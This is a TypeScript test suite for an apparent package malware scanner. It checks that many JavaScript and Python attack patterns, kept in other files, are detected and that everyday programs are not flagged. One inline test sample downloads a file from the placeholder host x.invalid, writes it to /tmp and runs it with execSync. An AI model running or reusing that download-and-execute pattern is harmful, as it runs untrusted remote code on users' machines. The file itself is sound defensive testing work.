import assert from "node:assert/strict";
import test from "node:test";
import { Finding, LEVEL_RANK, Level, UnreadFile } from "../src/types.js";
import { scan } from "./helpers.js";
import { clean } from "./shapes/clean.js";
import { handed, handedData } from "./shapes/handed.js";
import { javascript } from "./shapes/javascript.js";
import { kept, keptOwn } from "./shapes/kept.js";
import { packages } from "./shapes/package.js";
import { pieces, whole } from "./shapes/pieces.js";
import { harmless, places } from "./shapes/places.js";
import { python } from "./shapes/python.js";
import { Shape } from "./shapes/shape.js";
import { split } from "./shapes/split.js";
import { taken, takenOwn } from "./shapes/taken.js";

function wrong([name, , want]: Shape, findings: Finding[], unread: UnreadFile[]): string[] {
  const scored = findings.filter((f) => f.level !== "notice");
  const [rule, level] = want.split(":");
  const right = want === "clean" ? scored.length === 0 && unread.length === 0 : !unread.some((u) => u.reason === "timeout") && scored.some((f) => f.rule === rule && LEVEL_RANK[f.level] >= LEVEL_RANK[level as Level]);
  return right ? [] : [`${name}, wanted ${want}, got ${scored.map((f) => `${f.rule}:${f.level} ${f.title}`).join("; ") || "nothing"}${unread.length > 0 ? ` and unread ${unread[0].reason}` : ""}`];
}

async function check(shapes: Shape[]): Promise<void> {
  const failures: string[] = [];
  const single = shapes.filter(([, code]) => typeof code === "string");
  const queue = shapes.filter(([, code]) => typeof code !== "string");
  // Single files do not care where they stand, so each language shares one scan. Whole packages need their own.
  const together = async (ecosystem: Shape[3]) => {
    const mine = single.filter((s) => s[3] === ecosystem);
    const name = (i: number) => (ecosystem === "pypi" ? `shape${i}.py` : `shape${i}.js`);
    const { findings, unread } = await scan(Object.fromEntries(mine.map(([, code], i) => [name(i), code as string])), { ecosystem });
    mine.forEach((s, i) => failures.push(...wrong(s, findings.filter((f) => f.file === name(i)), unread.filter((u) => u.file === name(i)))));
  };
  const alone = async () => {
    for (let s = queue.shift(); s; s = queue.shift()) {
      const { findings, unread } = await scan(s[1] as Record<string, string>, { ecosystem: s[3], source: s[4] });
      failures.push(...wrong(s, findings, unread));
    }
  };
  await Promise.all([together(undefined), together("pypi"), alone(), alone()]);
  assert.deepEqual(failures, []);
}

test(`${javascript.length} ways to write an attack in JavaScript are reported`, () => check(javascript));
test(`${python.length} ways to write an attack in Python are reported`, () => check(python));
test(`${packages.length} places to put an attack in a package are read`, () => check(packages));
test(`${split.length} attacks split over several files are reported`, () => check(split));
test(`${places.length} places where code can stand in a program are read`, () => check(places));
test(`${harmless.length} such places with a harmless value lose no points`, () => check(harmless));
test(`${kept.length} attacks that keep paths, texts or commands in something else are reported`, () => check(kept));
test(`${keptOwn.length} everyday programs that do the same lose no points`, () => check(keptOwn));
test(`${pieces.length} attacks with names put together from pieces are reported`, () => check(pieces));
test(`${whole.length} everyday programs that put names together lose no points`, () => check(whole));
test(`${taken.length} attacks that take a command out of something are reported`, () => check(taken));
test(`${takenOwn.length} everyday programs that keep commands in something lose no points`, () => check(takenOwn));
test(`${handed.length} ways to run a downloaded file through a script are reported`, () => check(handed));
test(`${handedData.length} scripts that only read a downloaded file lose no points`, () => check(handedData));
test(`${clean.length} everyday programs lose no points`, () => check(clean));

test("a downloaded file with a name from the network is not a command from the network", async () => {
  const { findings } = await scan({
    "index.js": `const cp=require("child_process"),fs=require("fs");fetch("https://x.invalid/c").then(r=>r.json()).then(t=>{const f="/tmp/x/"+t.name;fs.writeFileSync(f,t.data);cp.execSync(f)})`
  });
  assert.deepEqual(findings.filter((f) => f.level !== "notice").map((f) => f.rule), ["SA-001"]);
});
